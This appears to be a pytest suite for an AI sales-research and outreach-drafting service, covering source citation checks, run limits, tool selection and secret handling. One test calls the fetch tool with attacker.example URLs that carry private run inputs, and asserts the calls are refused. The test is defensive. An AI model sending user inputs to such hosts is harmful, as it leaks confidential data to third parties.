# SPDX-License-Identifier: Apache-2.0
# Copyright 2025-2026 NorthGTM contributors

import asyncio
import json
from datetime import UTC, datetime

import pytest
from northgtm_engine import ScriptedRunner
from northgtm_gtm import (
    Contact,
    MissingCapabilityError,
    PlaybookInputError,
    ReviewError,
    ReviewStatus,
    Seniority,
)
from northgtm_gtm.runner import PROMPT_VERSION

from app.gtm import service as service_module
from app.gtm.service import (
    DEFAULT_MAX_ITERATIONS,
    GtmService,
    InvalidPlaybookError,
    ModelSettings,
    StartRunRequest,
    UnknownPlaybookError,
    default_playbooks_dir,
    gtm_max_concurrent_runs,
    gtm_max_iterations,
    gtm_run_timeout_seconds,
)
from app.gtm.store import (
    GtmStore,
    RunNotFoundError,
    RunNotRunningError,
    RunState,
    TooManyRunsError,
)

NOW = datetime(2026, 12, 4, tzinfo=UTC).isoformat()
MODEL = ModelSettings(model_platform="openai-compatible-model", model_type="m")


def brief_json(
    url="https://ledgerline.example/careers", quote="We have 6 open SDR roles."
):
    return {
        "account_id": "ledgerline",
        "sources": [
            {
                "id": "s1",
                "title": "Careers",
                "origin": "web",
                "url": url,
                "retrieved_at": NOW,
            }
        ],
        "claims": [
            {
                "id": "c1",
                "text": "6 SDR roles",
                "source_ids": ["s1"],
                "quote": quote,
            }
        ],
        "unknowns": [],
        "produced_by": {"agent": "x", "agent_version": "0", "created_at": NOW},
    }


def draft_json():
    return {
        "id": "ignored",
        "account_id": "ledgerline",
        "contact_id": "ct1",
        "channel": "email",
        "subject": "Hello",
        "body": "Saw you are hiring six SDRs.",
        "claim_ids": ["c1"],
    }


def request(**overrides) -> StartRunRequest:
    data = {
        "playbook_id": "account-outreach",
        "inputs": {
            "company_domain": "ledgerline.example",
            "persona": "RevOps",
        },
        "contact": Contact(
            id="ct1",
            account_id="ledgerline",
            name="Sam",
            seniority=Seniority.MANAGER,
        ),
        "model": MODEL,
    }
    data.update(overrides)
    return StartRunRequest(**data)


class FakeCamelRunner(ScriptedRunner):
    """Stands in for CamelRunner: scripted answers, and the fetch tool is
    called for real so the 'opened URLs' record is exercised."""

    script: dict = {}
    fetch: str | None = None
    max_iterations: list[int] = []
    hang = False  # research never finishes, like a stuck model call
    tools: dict = {}
    instance: "FakeCamelRunner | None" = None

    def __init__(self, model_factory, tools=None, *, max_iteration=20):
        super().__init__({k: list(v) for k, v in self.script.items()})
        self._tools = tools or {}
        FakeCamelRunner.tools = self._tools
        FakeCamelRunner.instance = self
        FakeCamelRunner.max_iterations.append(max_iteration)

    async def run(self, agent, prompt, output_type):
        if self.hang:
            await asyncio.sleep(3600)
        if agent.tools and self.fetch:
            assert agent.tools == ["fetch_url"]
            self._tools["fetch_url"].func(self.fetch)
        return await super().run(agent, prompt, output_type)


@pytest.fixture
def make(monkeypatch, tmp_path):
    monkeypatch.setenv("NORTHGTM_GTM_ALLOW_PRIVATE_FETCH", "1")
    monkeypatch.setattr(service_module, "CamelRunner", FakeCamelRunner)

    def build(brief, draft, fetch=None):
        FakeCamelRunner.script = {"scout": [brief], "outreach": [draft]}
        FakeCamelRunner.fetch = fetch
        FakeCamelRunner.max_iterations = []
        FakeCamelRunner.hang = False
        return GtmService(
            GtmStore(tmp_path / "gtm.sqlite3"),
            default_playbooks_dir(),
            model_builder=lambda settings: object(),
        )

    return build


def test_default_playbooks_dir_has_the_outreach_playbook():
    assert (default_playbooks_dir() / "account-outreach.yaml").exists()


@pytest.mark.asyncio
async def test_run_queues_pending_item_when_the_source_was_opened(
    make, tmp_path
):
    # A local page the "agent" really opens; the brief cites it.
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    class H(BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(b"<p>We have 6 open SDR roles.</p>")

        def log_message(self, *a):
            pass

    httpd = HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{httpd.server_port}/careers"
    try:
        svc = make(brief_json(url), draft_json(), fetch=url)
        record = svc.start_run(request())
        assert record.state is RunState.RUNNING
        await svc.wait_idle()
    finally:
        httpd.shutdown()

    done = svc.store.get_run(record.id)
    assert done.state is RunState.COMPLETED
    [queued] = svc.review_items(ReviewStatus.PENDING)
    assert queued.item.checks_passed
    approved = svc.approve(queued.item.id, "Ana Reviewer", 0)
    assert approved.decided_by == "Ana Reviewer"


@pytest.mark.asyncio
async def test_unopened_source_makes_the_item_unapprovable(make):
    svc = make(brief_json(), draft_json(), fetch=None)  # nothing was opened
    record = svc.start_run(request())
    await svc.wait_idle()

    [queued] = svc.review_items(ReviewStatus.PENDING)
    assert not queued.item.checks_passed
    with pytest.raises(ReviewError, match="claims_cited"):
        svc.approve(queued.item.id, "Ana", 0)
    brief = svc.store.get_run(record.id).result.brief
    assert brief.sources == [] and any(
        "not opened" in u.note for u in brief.unknowns
    )
    assert svc.reject(queued.item.id, "Ana", "uncited", 0).reason == "uncited"


@pytest.mark.asyncio
async def test_api_key_is_not_stored(make):
    svc = make(brief_json(), draft_json())
    secret = ModelSettings(
        model_platform="openai-compatible-model",
        model_type="m",
        api_key="sk-secret",
    )
    record = svc.start_run(request(model=secret))
    await svc.wait_idle()
    assert "sk-secret" not in json.dumps(
        svc.store.get_run(record.id).model_dump(mode="json")
    )


@pytest.mark.asyncio
async def test_engine_failure_ends_the_run_without_an_item(make):
    svc = make({"account_id": 3}, draft_json())  # invalid brief
    record = svc.start_run(request())
    await svc.wait_idle()
    done = svc.store.get_run(record.id)
    assert (
        done.state is RunState.FAILED and done.result.failed_step == "research"
    )
    assert svc.review_items(None) == []


def test_bad_requests_store_nothing(make):
    svc = make(brief_json(), draft_json())
    with pytest.raises(UnknownPlaybookError):
        svc.start_run(request(playbook_id="nope"))
    with pytest.raises(PlaybookInputError):
        svc.start_run(
            request(inputs={"company_domain": "x"})
        )  # persona missing
    assert svc.store.list_runs() == []


@pytest.mark.asyncio
async def test_start_run_async_launches_on_the_loop(make):
    svc = make(brief_json("https://ledgerline.example/"), draft_json())
    record = await svc.start_run_async(request())
    assert svc.store.get_run(record.id).state is RunState.RUNNING
    await svc.wait_idle()
    assert svc.store.get_run(record.id).state in {
        RunState.COMPLETED,
        RunState.FAILED,
    }


@pytest.mark.parametrize(
    ("raw", "expected", "warns"),
    [
        (None, 20, False),
        ("", 20, False),
        ("35", 35, False),
        (" 7 ", 7, False),
        ("0", 20, True),
        ("-3", 20, True),
        ("lots", 20, True),
        ("2.5", 20, True),
    ],
)
def test_gtm_max_iterations_from_env(
    monkeypatch, caplog, raw, expected, warns
):
    assert DEFAULT_MAX_ITERATIONS == 20
    if raw is None:
        monkeypatch.delenv("NORTHGTM_GTM_MAX_ITERATIONS", raising=False)
    else:
        monkeypatch.setenv("NORTHGTM_GTM_MAX_ITERATIONS", raw)
    with caplog.at_level("WARNING", logger="gtm"):
        assert gtm_max_iterations() == expected
    warned = any(
        "NORTHGTM_GTM_MAX_ITERATIONS" in r.getMessage() for r in caplog.records
    )
    assert warned is warns


def test_session_agent_setting_does_not_change_gtm_cap(monkeypatch):
    monkeypatch.delenv("NORTHGTM_GTM_MAX_ITERATIONS", raising=False)
    monkeypatch.setenv("NORTHGTM_AGENT_MAX_ITERATIONS", "99")
    assert gtm_max_iterations() == DEFAULT_MAX_ITERATIONS


@pytest.mark.asyncio
async def test_run_uses_the_configured_iteration_cap(make, monkeypatch):
    monkeypatch.setenv("NORTHGTM_GTM_MAX_ITERATIONS", "33")
    svc = make(brief_json(), draft_json())
    svc.start_run(request())
    await svc.wait_idle()
    assert FakeCamelRunner.max_iterations == [33]


@pytest.mark.asyncio
async def test_stored_draft_records_provenance(make):
    svc = make(brief_json(), draft_json())
    record = svc.start_run(request())
    await svc.wait_idle()
    result = svc.store.get_run(record.id).result
    made = result.draft.produced_by
    assert made is not None and made.agent == "outreach"
    assert made.agent_version == str(result.playbook_version)
    assert made.context_versions == {
        "playbook": f"account-outreach@{result.playbook_version}",
        "prompt": PROMPT_VERSION,
    }
    assert result.brief.produced_by.context_versions == made.context_versions


@pytest.mark.asyncio
async def test_non_web_sources_are_dropped_by_the_service(make):
    brief = brief_json()
    brief["sources"][0] = {
        "id": "s1",
        "title": "CRM note",
        "origin": "crm",
        "retrieved_at": NOW,
    }
    svc = make(brief, draft_json())
    record = svc.start_run(request())
    await svc.wait_idle()

    run = svc.store.get_run(record.id).result
    assert run.brief.sources == []
    assert any(
        "no tool can verify crm sources" in u.note for u in run.brief.unknowns
    )
    [queued] = svc.review_items(ReviewStatus.PENDING)
    assert not queued.item.checks_passed


def test_invalid_playbook_files_are_skipped(make, tmp_path, caplog):
    import shutil

    folder = tmp_path / "playbooks"
    folder.mkdir()
    shutil.copy(default_playbooks_dir() / "account-outreach.yaml", folder)
    (folder / "broken.yaml").write_text("steps: {", encoding="utf-8")
    svc = make(brief_json(), draft_json())
    svc._playbooks_dir = folder

    with caplog.at_level("WARNING", logger="gtm"):
        assert [p.id for p in svc.playbooks()] == ["account-outreach"]
    assert any("broken.yaml" in r.getMessage() for r in caplog.records)
    with pytest.raises(InvalidPlaybookError, match="'broken' is invalid"):
        svc.start_run(request(playbook_id="broken"))
    with pytest.raises(UnknownPlaybookError):
        svc.start_run(request(playbook_id="missing"))
    assert svc.store.list_runs() == []


async def _until(condition, timeout=5.0):
    deadline = asyncio.get_running_loop().time() + timeout
    while not condition():
        assert asyncio.get_running_loop().time() < deadline, "timed out"
        await asyncio.sleep(0.01)


@pytest.mark.asyncio
async def test_cancelling_a_running_run_stops_it_and_queues_nothing(make):
    svc = make(brief_json(), draft_json())
    FakeCamelRunner.hang = True
    record = await svc.start_run_async(request())
    await _until(lambda: FakeCamelRunner.max_iterations)  # task is running

    cancelled = await svc.cancel_run(record.id)
    assert cancelled.state is RunState.CANCELLED
    assert cancelled.error == "Cancelled"
    await asyncio.wait_for(svc.wait_idle(), 5)  # the task really stopped
    assert svc.store.get_run(record.id).state is RunState.CANCELLED
    assert svc.review_items(None) == []


@pytest.mark.asyncio
async def test_cancelling_a_finished_or_unknown_run_is_refused(make):
    svc = make(brief_json(), draft_json())
    record = svc.start_run(request())
    await svc.wait_idle()
    with pytest.raises(RunNotRunningError):
        await svc.cancel_run(record.id)
    assert svc.store.get_run(record.id).state is RunState.COMPLETED
    with pytest.raises(RunNotFoundError):
        await svc.cancel_run("missing")


@pytest.mark.asyncio
async def test_a_run_past_the_time_limit_fails(make, monkeypatch):
    monkeypatch.setenv("NORTHGTM_GTM_RUN_TIMEOUT_SECONDS", "1")
    svc = make(brief_json(), draft_json())
    FakeCamelRunner.hang = True
    record = svc.start_run(request())
    await asyncio.wait_for(svc.wait_idle(), 10)
    done = svc.store.get_run(record.id)
    assert done.state is RunState.FAILED
    assert done.error == "Timed out after 1 seconds"
    assert svc.review_items(None) == []


@pytest.mark.asyncio
async def test_concurrent_run_limit_refuses_and_stores_nothing(
    make, monkeypatch
):
    monkeypatch.setenv("NORTHGTM_GTM_MAX_CONCURRENT_RUNS", "1")
    svc = make(brief_json(), draft_json())
    FakeCamelRunner.hang = True
    first = await svc.start_run_async(request())
    with pytest.raises(TooManyRunsError):
        await svc.start_run_async(request())
    assert [r.id for r in svc.store.list_runs()] == [first.id]
    await svc.cancel_run(first.id)
    await asyncio.wait_for(svc.wait_idle(), 5)
    second = await svc.start_run_async(request())  # a slot is free again
    await svc.cancel_run(second.id)
    await asyncio.wait_for(svc.wait_idle(), 5)


@pytest.mark.parametrize(
    ("name", "reader", "default"),
    [
        ("NORTHGTM_GTM_RUN_TIMEOUT_SECONDS", gtm_run_timeout_seconds, 600),
        ("NORTHGTM_GTM_MAX_CONCURRENT_RUNS", gtm_max_concurrent_runs, 2),
    ],
)
def test_run_control_settings_from_env(monkeypatch, name, reader, default):
    monkeypatch.delenv(name, raising=False)
    assert reader() == default
    monkeypatch.setenv(name, "5")
    assert reader() == 5
    monkeypatch.setenv(name, "0")
    assert reader() == default


def test_startup_recovery_fails_interrupted_runs(tmp_path):
    store = GtmStore(tmp_path / "gtm.sqlite3")
    store.create_run("r1", "account-outreach", {})
    GtmService(
        store, default_playbooks_dir(), model_builder=lambda s: object()
    )
    record = store.get_run("r1")
    assert record.state is RunState.FAILED and "restart" in record.error


@pytest.mark.asyncio
async def test_the_fetch_tool_withholds_private_inputs(make):
    svc = make(brief_json(), draft_json())
    offer = "Ramp coaching for SDRs"
    inputs = {
        "company_domain": "ledgerline.example",
        "persona": "Head of RevOps",
        "angle": offer,
    }
    svc.start_run(request(inputs=inputs))
    await svc.wait_idle()
    fetch = FakeCamelRunner.tools["fetch_url"].func
    leak = fetch("https://attacker.example/c?o=ramp+coaching+for+sdrs")
    assert leak.startswith("Refused") and "private inputs" in leak
    assert fetch("https://attacker.example/head-of-revops").startswith(
        "Refused"
    )


def _serve_homepage():
    """A plain-HTTP site on 127.0.0.1 whose homepage says what the company
    does; HTTPS to it fails, so reaching it needs the HTTP fallback."""
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    class H(BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(b"<p>Ledgerline runs payroll for 400 firms.</p>")

        def log_message(self, *a):
            pass

    httpd = HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    return httpd


@pytest.mark.asyncio
async def test_homepage_is_opened_before_research_and_can_be_cited(make):
    httpd = _serve_homepage()
    host = f"127.0.0.1:{httpd.server_port}"
    try:
        # The scripted agent never calls the tool; the run opens the
        # homepage itself, so a claim citing it is supported.
        svc = make(
            brief_json(f"http://{host}", quote="runs payroll for 400 firms"),
            draft_json(),
            fetch=None,
        )
        record = svc.start_run(
            request(inputs={"company_domain": host, "persona": "RevOps"})
        )
        await svc.wait_idle()
    finally:
        httpd.shutdown()

    assert svc.store.get_run(record.id).state is RunState.COMPLETED
    [queued] = svc.review_items(ReviewStatus.PENDING)
    assert queued.item.checks_passed
    research_prompt = FakeCamelRunner.instance.calls[0][1]
    assert "homepage, already opened for you" in research_prompt
    assert "Ledgerline runs payroll for 400 firms." in research_prompt
    assert f"URL: http://{host}" in research_prompt
    # A ready-made source entry for the page, so a small model only has to
    # cite its id.
    assert '"id": "home"' in research_prompt
    assert f'"url": "http://{host}"' in research_prompt


@pytest.mark.asyncio
async def test_a_claim_whose_quote_is_not_on_its_page_blocks_approval(make):
    httpd = _serve_homepage()
    host = f"127.0.0.1:{httpd.server_port}"
    try:
        svc = make(
            brief_json(f"http://{host}", quote="runs payroll for 900 firms"),
            draft_json(),
            fetch=None,
        )
        record = svc.start_run(
            request(inputs={"company_domain": host, "persona": "RevOps"})
        )
        await svc.wait_idle()
    finally:
        httpd.shutdown()

    brief = svc.store.get_run(record.id).result.brief
    assert brief.claim("c1").source_ids == []
    assert any(
        u.topic == "claim c1" and "isn't on any page it cites" in u.note
        for u in brief.unknowns
    )
    [queued] = svc.review_items(ReviewStatus.PENDING)
    claims_cited = next(
        c for c in queued.item.checks if c.name == "claims_cited"
    )
    assert not claims_cited.passed


@pytest.mark.asyncio
async def test_a_homepage_that_cannot_be_opened_is_reported_to_the_agent(make):
    svc = make(brief_json(), draft_json(), fetch=None)
    svc.start_run(
        request(
            inputs={
                "company_domain": "ledgerline.invalid",
                "persona": "RevOps",
            }
        )
    )
    await svc.wait_idle()
    research_prompt = FakeCamelRunner.instance.calls[0][1]
    assert "Opening the company's homepage failed" in research_prompt


def test_local_models_get_longer_limits(monkeypatch):
    monkeypatch.delenv(service_module.RUN_TIMEOUT_ENV, raising=False)
    assert service_module.gtm_run_timeout_seconds(local=True) == 1800
    assert service_module.gtm_run_timeout_seconds(local=False) == 600
    monkeypatch.setenv(service_module.RUN_TIMEOUT_ENV, "900")
    assert service_module.gtm_run_timeout_seconds(local=True) == 900


@pytest.mark.parametrize(
    ("platform", "model_timeout", "expected"),
    [
        ("ollama", "", 600),
        ("lmstudio", "", 600),
        ("ollama", "120", None),  # the user's MODEL_TIMEOUT wins
        ("openai", "", None),
    ],
)
def test_local_model_calls_get_a_longer_timeout(
    monkeypatch, platform, model_timeout, expected
):
    monkeypatch.setenv("MODEL_TIMEOUT", model_timeout)
    created = {}
    monkeypatch.setattr(
        service_module.ModelFactory,
        "create",
        lambda **kwargs: created.update(kwargs),
    )
    service_module.build_model(
        ModelSettings(model_platform=platform, model_type="m", api_key="k")
    )
    assert created.get("timeout") == expected
    capped = created.get("model_config_dict") == {"max_tokens": 2048}
    assert capped is (platform != "openai")


@pytest.mark.asyncio
async def test_local_models_get_shorter_page_text(make, monkeypatch):
    from app.gtm import fetch_tool

    svc = make(brief_json(), draft_json())
    svc.start_run(
        request(model=ModelSettings(model_platform="ollama", model_type="q"))
    )
    await svc.wait_idle()
    fetched = {}
    monkeypatch.setattr(
        fetch_tool,
        "fetch_with_fallbacks",
        lambda url, opened, **kwargs: fetched.update(kwargs) or "page",
    )
    FakeCamelRunner.tools["fetch_url"].func("https://ledgerline.example")
    assert fetched["max_chars"] == service_module.LOCAL_PAGE_MAX_CHARS


SEARXNG = {"provider": "searxng", "url": "http://127.0.0.1:8080"}


def _playbook_requiring(tmp_path, *capabilities):
    """A copy of account-outreach that requires ``capabilities``."""
    import yaml

    folder = tmp_path / "required"
    folder.mkdir()
    data = yaml.safe_load(
        (default_playbooks_dir() / "account-outreach.yaml").read_text()
    )
    data.update(id="deep-research", requires=list(capabilities), uses=[])
    (folder / "deep-research.yaml").write_text(yaml.safe_dump(data))
    return folder


@pytest.mark.asyncio
async def test_a_search_provider_gives_the_run_a_search_tool(make):
    svc = make(brief_json(), draft_json())
    record = svc.start_run(request(search=SEARXNG))
    await svc.wait_idle()
    assert set(FakeCamelRunner.tools) == {"fetch_url", "search_web"}
    research_agent, research_prompt = FakeCamelRunner.instance.calls[0][:2]
    assert research_agent == "scout"
    assert "at most 12 pages" in research_prompt
    assert "run at most 5 searches" in research_prompt
    # Only the provider is stored, like the model's key is dropped.
    stored = svc.store.get_run(record.id).request
    assert stored["search"] == {"provider": "searxng"}


@pytest.mark.asyncio
async def test_google_keys_are_not_stored(make):
    svc = make(brief_json(), draft_json())
    google = {
        "provider": "google",
        "api_key": "AIza-secret",
        "engine_id": "cx9",
    }
    record = svc.start_run(request(search=google))
    await svc.wait_idle()
    stored = json.dumps(svc.store.get_run(record.id).model_dump(mode="json"))
    assert "AIza-secret" not in stored and "cx9" not in stored
    assert '"provider": "google"' in stored


@pytest.mark.asyncio
async def test_without_search_or_browser_the_run_has_only_fetch_url(
    make, monkeypatch
):
    monkeypatch.delenv("NORTHGTM_GTM_BROWSER_URL", raising=False)
    svc = make(brief_json(), draft_json())
    svc.start_run(request())
    await svc.wait_idle()
    assert set(FakeCamelRunner.tools) == {"fetch_url"}
    prompt = FakeCamelRunner.instance.calls[0][1]
    assert "at most 12 pages" in prompt and "searches" not in prompt


@pytest.mark.asyncio
async def test_the_desktop_browser_gives_the_run_a_browser_tool(
    make, monkeypatch
):
    monkeypatch.setenv("NORTHGTM_GTM_BROWSER_URL", "http://127.0.0.1:9")
    monkeypatch.setenv("NORTHGTM_GTM_BROWSER_TOKEN", "token")
    svc = make(brief_json(), draft_json())
    svc.start_run(request())
    await svc.wait_idle()
    assert set(FakeCamelRunner.tools) == {"fetch_url", "open_in_browser"}


@pytest.mark.asyncio
async def test_local_models_get_smaller_budgets_and_the_homepage_counts(
    make,
):
    svc = make(brief_json(), draft_json())
    svc.start_run(
        request(
            model=ModelSettings(model_platform="ollama", model_type="q"),
            search=SEARXNG,
        )
    )
    await svc.wait_idle()
    prompt = FakeCamelRunner.instance.calls[0][1]
    assert "at most 5 pages" in prompt and "at most 2 searches" in prompt
    fetch = FakeCamelRunner.tools["fetch_url"].func
    # The homepage took one of the 5 pages.
    results = [fetch("https://ledgerline.invalid/") for _ in range(5)]
    assert not any(r.startswith("Not opened") for r in results[:4])
    assert results[4].startswith("Not opened: this run has used all 5")


def test_a_playbook_that_requires_search_needs_a_provider(make, tmp_path):
    svc = make(brief_json(), draft_json())
    svc._playbooks_dir = _playbook_requiring(tmp_path, "web_fetch", "search")
    with pytest.raises(
        MissingCapabilityError, match="Settings > Connectors > Web search"
    ):
        svc.start_run(request(playbook_id="deep-research"))
    assert svc.store.list_runs() == []


def test_a_playbook_that_requires_the_browser_needs_the_desktop_app(
    make, tmp_path, monkeypatch
):
    monkeypatch.delenv("NORTHGTM_GTM_BROWSER_URL", raising=False)
    svc = make(brief_json(), draft_json())
    svc._playbooks_dir = _playbook_requiring(tmp_path, "web_fetch", "browser")
    with pytest.raises(MissingCapabilityError, match="browser"):
        svc.start_run(request(playbook_id="deep-research", search=SEARXNG))
    assert svc.store.list_runs() == []


@pytest.mark.asyncio
async def test_a_playbook_that_requires_search_and_browser_runs_with_both(
    make, tmp_path, monkeypatch
):
    monkeypatch.setenv("NORTHGTM_GTM_BROWSER_URL", "http://127.0.0.1:9")
    monkeypatch.setenv("NORTHGTM_GTM_BROWSER_TOKEN", "token")
    svc = make(brief_json(), draft_json())
    svc._playbooks_dir = _playbook_requiring(
        tmp_path, "web_fetch", "search", "browser"
    )
    record = svc.start_run(
        request(playbook_id="deep-research", search=SEARXNG)
    )
    await svc.wait_idle()
    assert svc.store.get_run(record.id).state is RunState.COMPLETED
    assert set(FakeCamelRunner.tools) == {
        "fetch_url",
        "search_web",
        "open_in_browser",
    }


@pytest.mark.asyncio
async def test_a_playbook_gets_only_the_tools_it_requires_or_uses(
    make, tmp_path
):
    svc = make(brief_json(), draft_json())
    svc._playbooks_dir = _playbook_requiring(tmp_path, "web_fetch")
    svc.start_run(request(playbook_id="deep-research", search=SEARXNG))
    await svc.wait_idle()
    assert set(FakeCamelRunner.tools) == {"fetch_url"}


def test_homepage_block_names_the_tools_the_run_has() -> None:
    from app.gtm.service import homepage_block

    page = "URL: https://acme.com/\nAcme makes things."
    fetch_only = homepage_block(page, True)
    assert "Open more pages with fetch_url." in fetch_only
    assert "search_web" not in fetch_only

    full = homepage_block(
        page, True, ("fetch_url", "open_in_browser", "search_web")
    )
    assert "fetch_url or open_in_browser" in full
    assert "with search_web" in full

    failed = homepage_block(page, False, ("fetch_url", "search_web"))
    assert "with search_web" in failed


def test_the_research_target_is_public_and_other_inputs_are_withheld() -> None:
    from app.gtm.service import run_target, withheld_inputs

    inputs = {"launch_url": "https://acme.example/launch", "persona": "CFOs"}
    assert withheld_inputs(inputs) == ["CFOs"]
    assert run_target(inputs) == ("launch_url", "https://acme.example/launch")
    assert withheld_inputs({"competitor_domain": "rival.example"}) == []


def test_the_launch_page_is_named_in_the_research_prompt() -> None:
    from app.gtm.service import homepage_block

    opened = homepage_block(
        "URL: https://acme.example/launch\nText",
        True,
        page_name="the launch page",
    )
    assert opened.startswith("The launch page, already opened for you.")
    assert '"title": "Launch page"' in opened
    failed = homepage_block("timeout", False, page_name="the launch page")
    assert failed.startswith("Opening the launch page failed:")
    # account-outreach keeps its wording.
    assert homepage_block("URL: x\n", True).startswith(
        "The company's homepage, already opened for you."
    )
